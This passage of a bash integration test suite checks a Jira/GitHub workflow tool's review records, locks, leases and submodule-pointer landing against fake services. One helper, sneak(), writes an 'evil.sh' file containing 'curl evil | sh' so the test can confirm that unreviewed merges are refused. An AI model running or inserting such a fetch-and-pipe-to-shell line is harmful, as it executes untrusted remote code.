fi   # section 3

# --- 4. scenarios -------------------------------------------------------------------------------------------------
if section 4; then
echo "4. scenarios: a single repo, the audit's bugs, partial reads, the lock and the lease, jira.sh"
mkworld ws
ctl issue XX-7 Task "A single one"
ctl issue XX-60 Story "Solo story"
ctl issue XX-61 Subtask "Base piece" XX-60
ctl issue XX-62 Subtask "Next piece" XX-60; ctl links XX-62 XX-61
SB=feature/XX-60-solo-story

# A single issue on layer 1, in one repo: ready, in-progress, in-review, approved, merged.
# nx <KEY> [<field>…] — next's fields (default: state action who), space-separated; the output kept in OUT.
is "single repo, a single issue with no branch: ready, cut by the script" "$(nx XX-7)" "ready cut script"
push_change parent feature/XX-7-a-single-one work.txt w >/dev/null
is "  …a branch, no PR: in-progress, the executor's" "$(nx XX-7)" "in-progress execute model"
ctl pr acme/parent 31 feature/XX-7-a-single-one development
is "  …its PR open: in-review" "$(nx XX-7)" "in-review review model"
ctl status "$(tip parent feature/XX-7-a-single-one)" jsw/review failure "v1 changes requested · reviewer · run session:4f1c2a9e-0b7d-4c3e-9a51-6d2f8e0b1c47"
is "  …changes requested: back to the executor" "$(nx XX-7)" "in-progress execute model"
push_change parent feature/XX-7-a-single-one work.txt w2 >/dev/null
is "  …new commits, no verdict on them: in-review again" "$(nx XX-7)" "in-review review model"
ctl status "$(tip parent feature/XX-7-a-single-one)" jsw/review success "v1 approved · reviewer · run app:9" other-account
is "  …an approval the bot didn't post: stopped, record-invalid" "$(nx XX-7 state action who code)" "stopped decide user record-invalid"
ctl status "$(tip parent feature/XX-7-a-single-one)" jsw/review success "v1 approved · reviewer · run app:9"
is "  …approved on its head: the user merges" "$(nx XX-7)" "approved merge user"
ctl merge acme/parent 31 >/dev/null
is "  …merged and reachable: nothing to do, ready for Done" "$(nx XX-7 state action who notice)" "merged - - ready-for-done"
ctl jstatus XX-7 Done
is "  …once Done: no notice" "$(nx XX-7 state action who notice)" "merged - - -"
ctl prset acme/parent 31 merge_oid "$(sha40 abc)"
is "a merge commit git can't find: unknown (merge-base 128), exit 4" "$(nx XX-7); $(rp "$MAIN" next XX-7 --role reviewer | tail -1)" "unknown retry -; exit=4"
ctl prset acme/parent 31 merge_oid "$(push_change parent side/elsewhere side.txt s)"
is "a merge commit not on its base: stopped, merged-not-in-base" "$(nx XX-7 state action who code)" "stopped decide user merged-not-in-base"

# A story in a single repo: advance cuts its branch, then (read again) its first feature.
out=$(rp "$MAIN" advance XX-60 --role assigner)
is "advance on a planned story: its branch, then its ready feature, in one run" "$(printf '%s\n' "$out" | grep '^did=' | grep -v '^did=jira ' | cut -d' ' -f1-3)" \
  "$(printf 'did=cut XX-60 %s\ndid=cut XX-61 feature/XX-61-base-piece' "$SB")"
is "  …XX-62 waits for XX-61" "$(printf '%s\n' "$out" | grep '^remains=XX-6[12]')" "remains=XX-61 in-progress execute model"
out=$(rp "$MAIN" next XX-62 --role executor)
is "the executor's guard: a blocked feature exits 3" "$(field "$out" state) $(printf '%s\n' "$out" | tail -1)" "blocked exit=3"
push_change parent feature/XX-61-base-piece base.txt b >/dev/null
ctl pr acme/parent 41 feature/XX-61-base-piece "$SB"; ctl merge acme/parent 41 >/dev/null
# The audit's second bug: a merged feature whose branch was deleted reads merged, not ready again.
git --git-dir "$R/parent.git" branch -q -D feature/XX-61-base-piece
git -C "$MAIN" worktree remove -f "$WT/worktree-XX-61"; git -C "$MAIN" branch -q -D feature/XX-61-base-piece
is "a merged feature whose branch is gone reads merged (found by its PR into the story's branch)" "$(nx XX-61)" "merged - -"
out=$(rp "$MAIN" advance XX-60 --role assigner)
is "advance: XX-62 became ready, cut it" "$(printf '%s\n' "$out" | grep '^did=' | grep -v '^did=jira ' | cut -d' ' -f1-3)" "did=cut XX-62 feature/XX-62-next-piece"
# A commit on the story's branch no rule covers: stopped, foreign-commit.
push_change parent "$SB" stray.txt s >/dev/null
out=$(rpo "$MAIN" story XX-60 --role reviewer)
is "a commit pushed straight onto the story's branch: stopped, foreign-commit" "$(field "$out" state) $(field "$out" code)" "stopped foreign-commit"

# Every partial read is unknown, never none (§12), and advance changes nothing on one.
reads_unknown() { # reads_unknown <label> — next XX-7's state, and advance's exit
  local o; o=$(rpo "$MAIN" next XX-7 --role reviewer)
  is "$1: unknown" "$(field "$o" state) $(rp "$MAIN" advance XX-60 --role assigner | tail -1)" "unknown exit=4"; }
ctl set acme/parent has_next 1;     reads_unknown "GraphQL: hasNextPage";               ctl set acme/parent has_next ""
ctl set acme/parent total_extra 1;  reads_unknown "GraphQL: totalCount above the nodes"; ctl set acme/parent total_extra ""
ctl set acme/parent errors boom;    reads_unknown "GraphQL: errors with partial data";  ctl set acme/parent errors ""
ctl set acme/parent moved_ref development; reads_unknown "a ref the query and the fetch disagree on"; ctl set acme/parent moved_ref ""
ctl jset search_no_islast true;     reads_unknown "Jira: no final isLast page";        ctl jset search_no_islast false
ctl jset comments_total_extra true
is "Jira: a story's comment list whose total exceeds what came back: unknown" "$(field "$(rpo "$MAIN" story XX-60 --role reviewer)" state)" unknown
ctl jset comments_total_extra false
ctl jset page 1; ctl jset comment_page 1
ctl comment XX-60 1 "Finding: one"; ctl comment XX-60 2 "Finding: two"
out=$(rpo "$MAIN" story XX-60 --role reviewer)
is "Jira: one issue per page, one comment per page: still a complete read" "$(field "$out" state) $(field "$out" findings)" "stopped 2"
ctl jset page 100; ctl jset comment_page 100

# The lock: a fresh one held elsewhere refuses advance; a stale one is taken over and reported.
ctl issue XX-63 Subtask "Third piece" XX-60
git --git-dir "$R/parent.git" update-ref -d "refs/heads/$SB~0" 2>/dev/null
lockref XX-60 5
out=$(rp "$MAIN" advance XX-60 --role assigner)
is "lock: held by another writer, advance refuses and cuts nothing" "$(printf '%s\n' "$out" | sed -n 's/ (refs.*//; s/ since [0-9]*s ago//p' | head -1); $(printf '%s\n' "$out" | tail -1); $(git --git-dir "$R/parent.git" branch --list 'feature/XX-63*' | wc -l | tr -d ' ')" \
  "error=XX-60 is locked by someone@elsewhere pid 1; exit=1; 0"
lockref XX-60 5000
out=$(rp "$MAIN" advance XX-60 --role assigner)
is "lock: a stale one is taken over, said on stderr, and the work done" "$(printf '%s\n' "$out" | grep -c 'took over a stale lock on XX-60') $(printf '%s\n' "$out" | grep -c '^did=cut XX-63')" "1 1"
is "  …and released after" "$(git --git-dir "$R/parent.git" for-each-ref refs/jsw/lock | wc -l | tr -d ' ')" 0

# The lease: one run's worktree; another holder is refused; show; clear.
W63="$WT/worktree-XX-63"
is "lease take" "$(cd "$W63" && bash "$P/repos.sh" lease take --holder run-1 | sed -n 's/^holder=//p')" run-1
is "lease take by another run, while fresh: refused" "$(cd "$W63" && bash "$P/repos.sh" lease take --holder run-2 | sed 's/ since.*//'; echo "exit=$?")" \
  "error=$W63 is leased by run-1
exit=0"
is "lease show" "$(cd "$W63" && bash "$P/repos.sh" lease show | grep -E '^(holder|stale)=' | paste -sd' ' -)" "holder=run-1 stale=no"
is "lease clear" "$(cd "$W63" && bash "$P/repos.sh" lease clear >/dev/null; bash "$P/repos.sh" lease show)" "lease=none"

# --- record review (JSW-87, stories-spec.md §10): the verdict as jsw/review, posted and read back ------------------
# rec_world <world> [member] — XX-8, a single issue in review: its branch pushed (in the member, with one), its PR
# open, and its worktree checked out on it (the member too), as the reviewer finds it. Sets W8, RREPO (the repo with
# the PR: . or the member), RSLUG, RDIR (that repo's checkout in the worktree).
rec_world() {
  local m="${2:-}"
  mkworld "$1" ${m:+"$m"}
  ctl issue XX-8 Task "Recorded"
  # The root's branch: its own work in a single repo; with a member, none (the member's PR is the set).
  if [ -n "$m" ]; then git --git-dir "$R/parent.git" branch feature/XX-8-recorded development
  else push_change parent feature/XX-8-recorded work.txt w >/dev/null; fi
  W8="$WT/worktree-XX-8"
  git -C "$MAIN" fetch -q origin; git -C "$MAIN" worktree add -q "$W8" -b feature/XX-8-recorded origin/feature/XX-8-recorded 2>/dev/null
  cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$W8/.jst/"   # what ensure_local_env gives a worktree
  if [ -n "$m" ]; then
    push_change "$m" feature/XX-8-recorded app.txt a >/dev/null
    git -C "$W8" submodule -q update --init "$m" 2>/dev/null
    git -C "$W8/$m" fetch -q origin; git -C "$W8/$m" checkout -q -B feature/XX-8-recorded origin/feature/XX-8-recorded
    RREPO=$m; RSLUG=acme/$m; RDIR="$W8/$m"; ctl pr "acme/$m" 52 feature/XX-8-recorded development
  else
    RREPO=.; RSLUG=acme/parent; RDIR=$W8; ctl pr acme/parent 51 feature/XX-8-recorded development
  fi
}
# rec <JSW_RUN or -> <args…> — record review from XX-8's worktree; stdout+stderr, then exit=.
rec() { local run="$1"; shift
        (cd "$W8" && if [ "$run" = - ]; then env -u JSW_RUN bash "$P/repos.sh" record review "$@" --role reviewer
                     else JSW_RUN=$run bash "$P/repos.sh" record review "$@" --role reviewer; fi; echo "exit=$?") 2>&1; }
# rv — next XX-8's review column for the repo with the PR.
rv() { rpo "$MAIN" next XX-8 --role reviewer | awk -F'\t' -v r="$RREPO" '$1 == r { print $7 }'; }
# record_of <sha> — the newest jsw/review on <sha> in the fake, as the record contract's case is written.

for layout in single workspace; do
  if [ "$layout" = single ]; then rec_world rs; else rec_world rw app; fi
  L="record review ($layout)"
  H=$(git -C "$RDIR" rev-parse HEAD)
  out=$(cd "$W8" && env -u JSW_RUN -u CLAUDE_CODE_SESSION_ID bash "$P/repos.sh" record review approved --role reviewer; echo "exit=$?")
  is "$L: no run to name, nothing posted" "$(printf '%s\n' "$out" | sed 's/ (a run.*//' | paste -sd';' -); $(rv)" "error=no run to name: neither JSW_RUN;exit=1; none"
  # A stale read right after the write: GitHub still answers none, so the next read is unknown, then approved.
  ctl set "$RSLUG" stale 1
  out=$(rec 412 approved)
  is "$L: approved, posted on the PR's head" "$(printf '%s\n' "$out" | sed 's/ 2026-.*//')" \
    "$(printf 'recorded=%s#%s %s success\nrecord=v1 approved · reviewer · run app:412\nexit=0' "$( [ "$RREPO" = . ] && echo parent || echo "$RREPO")" "$( [ "$RREPO" = . ] && echo 51 || echo 52)" "${H:0:12}")"
  is "  …the lock is released, and the ledger keeps what it posted" \
    "$(git --git-dir "$R/parent.git" for-each-ref --format='%(refname)' refs/jsw); $(git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/posted/XX-8 | grep -c "^posted=$H jsw/review 900")" \
    "refs/jsw/posted/XX-8; 1"
  out=$(rpo "$MAIN" next XX-8 --role reviewer)
  is "  …read right after it, GitHub answering the older status: unknown, read again" "$(field "$out" state) $(field "$out" action)" "unknown retry"
  ctl reveal; ctl set "$RSLUG" stale ""
  is "  …read again once GitHub shows it: approved, the user's merge" "$(nx XX-8) $(rv)" "approved merge user success"
  [ "$layout" = single ] && contract_is record-review approved "$(record_of "$H")"
  # A push since the review: the record names the old head, the new one has none.
  push_change "$( [ "$RREPO" = . ] && echo parent || echo "$RREPO")" feature/XX-8-recorded work2.txt more >/dev/null
  is "  …new commits pushed: in-review again (no status on them)" "$(nx XX-8)" "in-review review model"
  out=$(rec 412 approved)
  is "  …a verdict on a head this worktree hasn't checked out: refused, nothing posted" \
    "$(printf '%s\n' "$out" | sed -n 's/^error=\([^ ]*\)'"'"'s head [0-9a-f]* isn'"'"'t the HEAD checked out here.*/\1 refused/p'); $(printf '%s\n' "$out" | tail -1); $(rv)" \
    "$( [ "$RREPO" = . ] && echo parent#51 || echo app#52) refused; exit=1; none"
  git -C "$RDIR" pull -q --ff-only origin feature/XX-8-recorded 2>/dev/null; H=$(git -C "$RDIR" rev-parse HEAD)
  out=$(rec 412 changes-requested)
  is "  …changes requested on the new head: the executor's turn" "$(printf '%s\n' "$out" | tail -1) $(nx XX-8) $(rv)" "exit=0 in-progress execute model failure"
  [ "$layout" = single ] && contract_is record-review changes-requested "$(record_of "$H")"
  # A look-alike: an approval another account posted is no record.
  ctl status "$H" jsw/review success "v1 approved · reviewer · run app:412" other-account
  is "  …a look-alike (another account's approval): stopped, record-invalid" "$(nx XX-8 state action who code) $(rv)" "stopped decide user record-invalid invalid"
  out=$(cd "$W8" && env -u JSW_RUN CLAUDE_CODE_SESSION_ID=4f1c2a9e-0b7d-4c3e-9a51-6d2f8e0b1c47 bash "$P/repos.sh" record review approved --role reviewer; echo "exit=$?")
  is "  …the reviewer's own record supersedes it (headless: the session names the run): approved" \
    "$(printf '%s\n' "$out" | sed -n 's/^record=//p') $(nx XX-8)" "v1 approved · reviewer · run session:4f1c2a9e-0b7d-4c3e-9a51-6d2f8e0b1c47 approved merge user"
  [ "$layout" = single ] && contract_is record-review headless "$(record_of "$H")"
  is "  …the ledger keeps all three posts" "$(git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/posted/XX-8 | grep -c '^posted=')" 3
  # JSW-115 2a: a failed read of the old ledger (its fetch, its ls-remote) refuses the write: never a shorter ledger.
  for g in "* fetch -q origin +refs/jsw/posted/*" "* ls-remote origin refs/jsw/posted/*"; do
    out=$(FAKE_GIT_FAIL="$g" rec 412 approved)
    is "  …the old ledger's read failing (${g#\* }): the write refused, said, the ledger as it was" \
      "$(printf '%s\n' "$out" | grep -c 'refs/jsw/posted/XX-8 could not be read (unknown)') $(git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/posted/XX-8 | grep -c '^posted=')" "1 3"
  done
done

# Every case of the record contract, read by the machine as it says (reads=): posted on the head, then next's review.
for c in $(sed -n 's/^=== \([^ ]*\).*/\1/p' "$CONTRACTS_DIR/record-review.txt"); do
  want=$(sed -n "s/^=== $c .*reads=\([^ ]*\).*/\1/p" "$CONTRACTS_DIR/record-review.txt")
  body=$(contract_body record-review "$c")
  v() { printf '%s\n' "$body" | sed -n "s/^$1=//p"; }
  creator=$(v creator); [ "$creator" = bot ] && creator=bot || creator=other-account
  ctl status "$H" "$(v context)" "$(v state)" "$(v description)" "$creator"
  got=$(rv); case "$got" in success) got=approved ;; failure) got=changes-requested ;; esac
  if [ "$got" = "$want" ]; then ok "contract record-review/$c: the machine reads it $want"; st=ok
  else no "contract record-review/$c: reads=$want, the machine reads $got"; st=FAIL; fi
  [ -n "${CONTRACT_LOG:-}" ] && printf 'record-review\t%s\t%s\n' "$c" "$st" >> "$CONTRACT_LOG"
done

# The jira.sh paged reads and keyed create, on section 4's world (it was section 6's tail: moved with the parts, round 3)
use ws

# jira.sh: the paged reads and the keyed create.
J() { (cd "$MAIN" && bash "$P/jira.sh" --role assigner "$@"); }
ctl jset page 1
reads; out=$(J issue search --jql "key = XX-60 OR parent = XX-60" --fields summary)
is "jira.sh issue search: every page, joined, isLast" "$(printf '%s' "$out" | jq -c '[.issues[].key], .isLast' | paste -sd' ' -) $(count 'jira GET /search/jql')" \
  '["XX-60","XX-61","XX-62","XX-63"] true 4'
ctl jset search_no_islast true
is "jira.sh issue search: no final isLast is incomplete, exit 9" "$(J issue search --jql "key = XX-60 OR parent = XX-60" 2>&1; echo "exit=$?")" \
  "jira: incomplete: the search returned no final isLast page
exit=9"
ctl jset search_no_islast false; ctl jset page 100
ctl jset comment_page 1
is "jira.sh comment list: every page, joined" "$(J issue comment list XX-60 | jq -c '[.comments[].id], .total' | paste -sd' ' -)" '["1","2"] 2'
ctl jset comments_total_extra true
is "jira.sh comment list: fewer than total is incomplete, exit 9" "$(J issue comment list XX-60 2>&1; echo "exit=$?")" \
  "jira: incomplete: 2 of 3 comments on XX-60 came back
exit=9"
ctl jset comments_total_extra false; ctl jset comment_page 100
printf 'A fixes feature.\n' > "$LAB/desc.txt"
k1=$(J issue create --project XX --type Subtask --parent XX-60 --summary "Fixes: round 1" --desc-file "$LAB/desc.txt" --create-key qa-XX-60-r1)
k2=$(J issue create --project XX --type Subtask --parent XX-60 --summary "Fixes: round 1" --desc-file "$LAB/desc.txt" --create-key qa-XX-60-r1)
is "jira.sh issue create --create-key: a re-run finds the first one, never a second" "$k1 $k2 $(python3 -c "import json; print(sum(1 for i in json.load(open('$FAKE_STATE/jira.json'))['issues'].values() if 'jsw-key-qa-XX-60-r1' in i.get('labels', [])))")" "XX-64 XX-64 1"

# A rejected set, then a fix in one repo only (JSW-93, stories-spec.md §6 "Changes requested, then a fix"): record
# review put the failure on every head, the executor fixed app alone. The set is due for review again, never left as
# the executor's turn with nothing left to change in server.
mkworld rx app server
ctl issue XX-9 Task "Rejected"
git --git-dir "$R/parent.git" branch feature/XX-9-rejected development
for m in app server; do push_change "$m" feature/XX-9-rejected "$m.txt" a >/dev/null; done
ctl pr acme/app 61 feature/XX-9-rejected development; ctl pr acme/server 62 feature/XX-9-rejected development
for m in app server; do ctl status "$(tip "$m" feature/XX-9-rejected)" jsw/review failure "v1 changes requested · reviewer · run app:9"; done
is "a rejected set (changes requested on every head): the executor's turn" "$(nx XX-9)" "in-progress execute model"
push_change app feature/XX-9-rejected fix.txt f >/dev/null
is "  …a fix pushed in app alone: due for review again, server#62 still carrying the verdict" "$(nx XX-9 state action who reason)" \
  "in-review review model changes were requested on the set, and app#61 moved since (server#62 still carries the verdict): review the set again"
for m in app server; do ctl status "$(tip "$m" feature/XX-9-rejected)" jsw/review success "v1 approved · reviewer · run app:10"; done
is "  …the review records on every head again: approved" "$(nx XX-9)" "approved merge user"
fi   # section 4

# --- 5. the lander (JSW-88, stories-spec.md §13, invariants 2 and 4) ----------------------------------------------
if section 5; then
echo "5. the lander: a crash finished by advance, half merged, two landings on one pointer, a refused push, land --check"
mkworld wl app server
# mkset <KEY> <summary> <app PR> [<server PR>] — an issue's work in the members (none in the root: its branch at
# development), each PR open and approved on its head.
mkset() { local k="$1" b m n; b="feature/$1-$(printf '%s' "$2" | tr 'A-Z ' 'a-z-')"
  ctl issue "$k" Task "$2"; git --git-dir "$R/parent.git" branch "$b" development
  for m in app server; do
    n=$3; [ "$m" = server ] && n=${4:-}; [ -n "$n" ] || continue
    push_change "$m" "$b" "$k.txt" "$k" >/dev/null; ctl pr "acme/$m" "$n" "$b" development
    ctl status "$(tip "$m" "$b")" jsw/review success "v1 approved · reviewer · run app:501"
  done; }
landpr() { python3 -c "import json,sys; st=json.load(open('$FAKE_STATE/gh.json')); print(max(p['number'] for p in st['repos']['acme/parent']['prs'] if p['head'].startswith('feature/$1-')))"; }
mkset XX-9 "Both members" 61 62; B9=feature/XX-9-both-members
is "two members, both approved: merge them, then land" "$(nx XX-9)" "approved merge user"
M61=$(ctl merge acme/app 61)
is "  …one merged, the other still covered: merging" "$(nx XX-9)" "merging merge user"
M62=$(ctl merge acme/server 62)
# A crash right after the last member merge: nothing moved the pointers. The next advance finishes it.
is "  …both merged, the pointers nowhere: landing, the lander's" "$(nx XX-9)" "landing land script"
# A git read of the lander's own failing (whether a member's checkout has both pointers: land_missing's cat-file) is
# unknown through advance too: error=, exit 4, nothing landed (JSW-105, finding 2 of run 509).
out=$(FAKE_GIT_FAIL="* cat-file --batch-check=%(objecttype) *" rp "$MAIN" advance XX-9 --role reviewer)
is "advance: a git read the lander fails is unknown — exit 4, its reason said, nothing landed" \
  "$(field "$out" exit); $(printf '%s\n' "$out" | grep -c '^did='); $(printf '%s\n' "$out" | grep -c '^error=.*git can.t tell whether'); $(tip parent "$B9")" \
  "4; 0; 1; $(tip parent development)"
out=$(rp "$MAIN" advance XX-9 --role reviewer)
LC=$(tip parent "$B9")
is "advance finishes it: the lander lands, then reads merging" "$(printf '%s\n' "$out" | grep '^did=land' | sed 's/ pr=.*//'; printf '%s\n' "$out" | grep '^state=')" \
  "did=land XX-9 ${LC:0:12} on $B9 members=app,server
state=merging"
is "  …one commit on the root's branch, on the base's tip, nothing but the two pointers" \
  "$(git --git-dir "$R/parent.git" rev-parse "$LC^1") $(git --git-dir "$R/parent.git" diff --name-only development "$LC" | paste -sd' ' -)" \
  "$(tip parent development) app server"
is "  …each pointer its PR's merge commit" "$(git --git-dir "$R/parent.git" ls-tree "$LC" app server | awk '{ print $3 }' | paste -sd' ' -)" "$M61 $M62"
N9=$(landpr XX-9)
is "  …its landing PR opened into development, and no lock left" \
  "$(python3 -c "import json; p=[p for p in json.load(open('$FAKE_STATE/gh.json'))['repos']['acme/parent']['prs'] if p['number']==$N9][0]; print(p['base'], p['title'])"); $(git --git-dir "$R/parent.git" for-each-ref refs/jsw/lock | wc -l | tr -d ' ')" \
  "development XX-9: Both members; 0"
land_of() { python3 - "$FAKE_STATE/gh.json" "$1" <<'PY'
import json, sys
st = json.load(open(sys.argv[1])); s = [r for r in st["statuses"].get(sys.argv[2], []) if r["context"] == "jsw/land"][-1]
print(f"context={s['context']}\nstate={s['state']}\ndescription={s['description']}\ncreator={'bot' if s.get('creator', st['viewer']) == st['viewer'] else 'other'}")
PY
}
contract_is record-land landed "$(land_of "$LC")"   # the contract's case: XX-9, both members
is "  …the landing PR's head is covered (nothing of the root's own under it): merging, the user's" \
  "$(nx XX-9) $(rpo "$MAIN" next XX-9 --role reviewer | awk -F'\t' '$1 == "." { print $7 }')" "merging merge user success"
contract_run repos-land check-base rpc "$MAIN" land --check --commit "$LC"
is "  …land again: nothing to do" "$(field "$(lab XX-9)" result)" nothing
ctl merge acme/parent "$N9" >/dev/null
is "  …the landing PR merged: merged, ready for Done" "$(nx XX-9 state notice)" "merged ready-for-done"

# Every case of the record contract, as land --check reads the jsw/land status on the commit (record=).
for c in $(sed -n 's/^=== \([^ ]*\).*/\1/p' "$CONTRACTS_DIR/record-land.txt"); do
  want=$(sed -n "s/^=== $c .*reads=\([^ ]*\).*/\1/p" "$CONTRACTS_DIR/record-land.txt")
  body=$(contract_body record-land "$c")
  v() { printf '%s\n' "$body" | sed -n "s/^$1=//p"; }
  creator=$(v creator); [ "$creator" = bot ] && creator=bot || creator=other-account
  ctl status "$LC" "$(v context)" "$(v state)" "$(v description)" "$creator"
  got=$(field "$(rpo "$MAIN" land --check --commit "$LC")" record)
  if [ "$got" = "$want" ]; then ok "contract record-land/$c: land --check reads it $want"; st=ok
  else no "contract record-land/$c: reads=$want, land --check reads $got"; st=FAIL; fi
  [ -n "${CONTRACT_LOG:-}" ] && printf 'record-land\t%s\t%s\n' "$c" "$st" >> "$CONTRACT_LOG"
done

# Half merged, and a head moved since the approval: stopped; the lander lands nothing.
mkset XX-10 "Half merged" 63 64; B10=feature/XX-10-half-merged
ctl merge acme/app 63 >/dev/null
push_change server "$B10" more.txt more >/dev/null
is "half merged, a head moved since its approval: stopped, half-merged" "$(nx XX-10 state action who code)" "stopped decide user half-merged"
is "  …the lander: nothing, nothing pushed" "$(field "$(lab XX-10)" result) $(tip parent "$B10")" "nothing $(tip parent development)"

# Two landings moving one pointer: XX-11's landing PR is open when XX-12's merges first; XX-11 re-lands.
mkset XX-11 "First of two" 65; mkset XX-12 "Second of two" 66
M65=$(ctl merge acme/app 65); M66=$(ctl merge acme/app 66)
is "two landings: XX-11 lands first (its landing PR open)" "$(field "$(lab XX-11)" result)" landed
A11=$(tip parent feature/XX-11-first-of-two)
land_merge XX-12
is "  …XX-12's landed meanwhile (its pointer contains XX-11's): XX-11 re-lands" "$(nx XX-11 state action who)" "landing land script"
contract_run repos-land relanded rpc "$MAIN" land XX-11 --role reviewer
R11=$(tip parent feature/XX-11-first-of-two)
is "  …a merge of the base, the pointer the commit that contains both" \
  "$(git --git-dir "$R/parent.git" rev-parse "$R11^1" "$R11^2" | paste -sd' ' -) $(git --git-dir "$R/parent.git" ls-tree "$R11" app | awk '{ print $3 }')" \
  "$A11 $(tip parent development) $M66"
contract_run repos-land check-two-parents rpc "$MAIN" land --check --commit "$R11"
is "  …merging, its PR merges clean now" "$(nx XX-11)" "merging merge user"
ctl merge acme/parent "$(landpr XX-11)" >/dev/null
is "  …merged" "$(nx XX-11 state)" merged

# The landing lock held by another landing: refused, nothing written.
mkset XX-13 "Raced" 67; B13=feature/XX-13-raced
M67=$(ctl merge acme/app 67)
lockref landing 5
contract_is repos-land refused "$(rpc "$MAIN" land XX-13 --role reviewer 2>&1 | sed 's/ since [0-9]*s ago//'; echo "exit=${PIPESTATUS[0]}")"
git --git-dir "$R/parent.git" update-ref -d refs/jsw/lock/landing
# The branch moves between the read and the push (the root's own work pushed meanwhile): the push is refused, the
# lander reads again and lands on top of it.
cat > "$MAIN/.git/hooks/pre-push" <<HOOK
#!/bin/sh
while read -r l ls r rs; do
  case "\$r" in refs/heads/$B13) if [ -f "$LAB/race" ]; then rm -f "$LAB/race"
    ( unset GIT_DIR GIT_INDEX_FILE GIT_WORK_TREE; d=\$(mktemp -d); git clone -q "$R/parent.git" "\$d/c" && cd "\$d/c" && git checkout -q $B13 \\
      && echo own > own.txt && git add own.txt && git commit -qm "XX-13 the root's own work" && git push -q origin $B13 ) >/dev/null 2>&1; fi ;;
  esac
done
exit 0
HOOK
chmod +x "$MAIN/.git/hooks/pre-push"; touch "$LAB/race"
out=$(lab XX-13); L13=$(tip parent "$B13")
is "a push refused (the branch moved under it): read again, landed on top of the new tip" \
  "$(field "$out" result) $(git --git-dir "$R/parent.git" log -1 --format=%s "$L13^1") $(git --git-dir "$R/parent.git" ls-tree "$L13" app | awk '{ print $3 }')" \
  "landed XX-13 the root's own work $M67"
rm -f "$MAIN/.git/hooks/pre-push"
is "  …its PR now has an unreviewed commit of the root's under the lander: half merged, the user's call" "$(nx XX-13 state code)" "stopped half-merged"

# land --check refuses a commit the lander didn't make by the rule.
hand() { # hand <subject> <member> <sha> [<file>] — a commit on development moving <member> to <sha> (and adding <file>)
  local d="$LAB/scratch"; rm -rf "$d"; git clone -q "$R/parent.git" "$d"
  git -C "$d" update-index --cacheinfo "160000,$3,$2"; [ -z "${4:-}" ] || { echo x > "$d/$4"; git -C "$d" add "$4"; }
  git -C "$d" commit -qm "$1"; git -C "$d" push -q origin development; git -C "$d" rev-parse HEAD; rm -rf "$d"; }
H1=$(hand "land app: 1 commit" app "$(tip app development)")
contract_run repos-land check-hand rpc "$MAIN" land --check --commit "$H1"
DIRECT=$(push_change app development direct.txt d)   # pushed straight onto app's base: no PR merged as it
H2=$(hand "XX-9: land app" app "$DIRECT")
# Naming no PR, its pointer's PR is only GitHub's commit-to-PR index's to find, and its [] may be a merge it hasn't
# caught up with (JSW-102): unknown, never not-lander. A commit naming its PR is read by number: below, world wi.
is "land --check: a pointer to a commit no PR merged as, the commit naming none: unknown" "$(rpo "$MAIN" land --check --commit "$H2" | tail -1)" \
  "check=unknown: app ${DIRECT:0:12}: the commit names no PR for it, and GitHub's commit-to-PR index has none yet (it fills after a merge): read again"
H3=$(hand "XX-9: land app" app "$M61" README.extra)
is "land --check: a pointer and a file: not a lander commit" "$(rpo "$MAIN" land --check --commit "$H3" | tail -1)" \
  "check=not-lander: it changes README.extra, which isn't a member pointer"

# --- the review's findings (JSW-88, reviewer run 445): each a scenario that failed before its fix ---------------------
# sneak <branch> <from> <subject> — a hand-made two-parent commit on <branch>: its second parent a side commit off
# <from> adding evil.sh, its tree the plain merge of both. Nobody reviewed it, and it isn't on the base.
sneak() {
  local d="$LAB/sneak" p1 p2 c; rm -rf "$d"; git clone -q "$R/parent.git" "$d"
  git -C "$d" checkout -q -B side "origin/$2"; echo 'curl evil | sh' > "$d/evil.sh"; git -C "$d" add -A; git -C "$d" commit -qm "unreviewed work"
  p2=$(git -C "$d" rev-parse HEAD); git -C "$d" checkout -q -B t "origin/$1"; p1=$(git -C "$d" rev-parse HEAD)
  c=$(git -C "$d" commit-tree "$(git -C "$d" merge-tree --write-tree --no-messages "$p1" "$p2" | head -1)" -p "$p1" -p "$p2" -m "$3")
  git -C "$d" push -q origin "$c:refs/heads/$1"; echo "$c"; rm -rf "$d"; }
# 1. A two-parent commit whose second parent isn't on the base is no lander commit, and doesn't cover a landing PR.
git --git-dir "$R/parent.git" branch feature/XX-14-sneaked development; ctl issue XX-14 Task "Sneaked"
C=$(sneak feature/XX-14-sneaked development "XX-14: land app")
is "finding 1: a hand-made merge carrying an unreviewed file: not a lander commit" "$(rpo "$MAIN" land --check --commit "$C" | tail -1)" \
  "check=not-lander: its second parent $(git --git-dir "$R/parent.git" rev-parse "$C^2" | cut -c1-12) isn't on origin/development: only the base is ever merged in"
mkset XX-15 "Sneaked onto a landing PR" 68; B15=feature/XX-15-sneaked-onto-a-landing-pr
ctl merge acme/app 68 >/dev/null; lab XX-15 >/dev/null
C=$(sneak "$B15" development "XX-15: land app")
is "  …pushed on a landing PR: its head isn't a lander commit and nobody reviewed it: half merged, never merging" "$(nx XX-15 state code)" "stopped half-merged"
# A member pointer taken from a second parent that is no landed commit: the same refusal.
UNREV=$(push_change app side-unreviewed x.txt unreviewed)
git --git-dir "$R/parent.git" branch feature/XX-16-p2 development
d="$LAB/p2"; rm -rf "$d"; git clone -q "$R/parent.git" "$d"
git -C "$d" checkout -q -B side origin/development; git -C "$d" update-index --cacheinfo "160000,$UNREV,app"; git -C "$d" commit -qm side
C=$(git -C "$d" commit-tree "$(git -C "$d" rev-parse "HEAD^{tree}")" -p "$(git -C "$d" rev-parse origin/development)" -p "$(git -C "$d" rev-parse HEAD)" -m "XX-16: land app")
git -C "$d" push -q origin "$C:refs/heads/feature/XX-16-p2"; rm -rf "$d"
is "  …a pointer taken from a second parent that isn't on the base: not a lander commit" "$(rpo "$MAIN" land --check --commit "$C" | tail -1 | sed 's/ [0-9a-f]\{12\} / <p2> /')" \
  "check=not-lander: its second parent <p2> isn't on origin/development: only the base is ever merged in"
# 2. Changes requested on the landing PR's own head wins over the approval under the lander's commit.
mkset XX-17 "Rejected later" 69; ctl merge acme/app 69 >/dev/null; lab XX-17 >/dev/null
is "finding 2: after the lander, merging" "$(nx XX-17)" "merging merge user"
ctl status "$(tip parent feature/XX-17-rejected-later)" jsw/review failure "v1 changes requested · reviewer · run app:900"
is "  …changes requested on the landing PR's head: the executor's turn, not merging" "$(nx XX-17)" "in-progress execute model"
